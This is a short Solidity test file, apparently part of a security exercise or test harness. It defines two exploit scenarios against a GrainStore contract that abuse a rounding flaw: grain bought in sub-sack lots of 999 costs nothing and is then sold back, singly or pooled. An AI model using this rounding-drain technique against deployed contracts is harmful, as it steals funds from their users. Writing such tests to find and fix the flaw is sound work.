// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Scenario} from "./Scenario.sol";
import {GrainStore} from "../src/GrainStore.sol";

/// Never pays anything: less than a sack costs nothing.
contract FreeGrain is Scenario {
    function exploit() internal override {
        for (uint256 n; n < 8; n++) {
            store.buy{value: store.costOf(999)}(999);
            store.sell(999);
        }
    }
}

/// Collects free grain in small lots and sells it a sack at a time.
contract FreeLotsSoldTogether is Scenario {
    function exploit() internal override {
        for (uint256 n; n < 8; n++) {
            store.buy{value: store.costOf(999)}(999);
            store.buy{value: store.costOf(999)}(999);
            store.sell(1998);
        }
    }
}
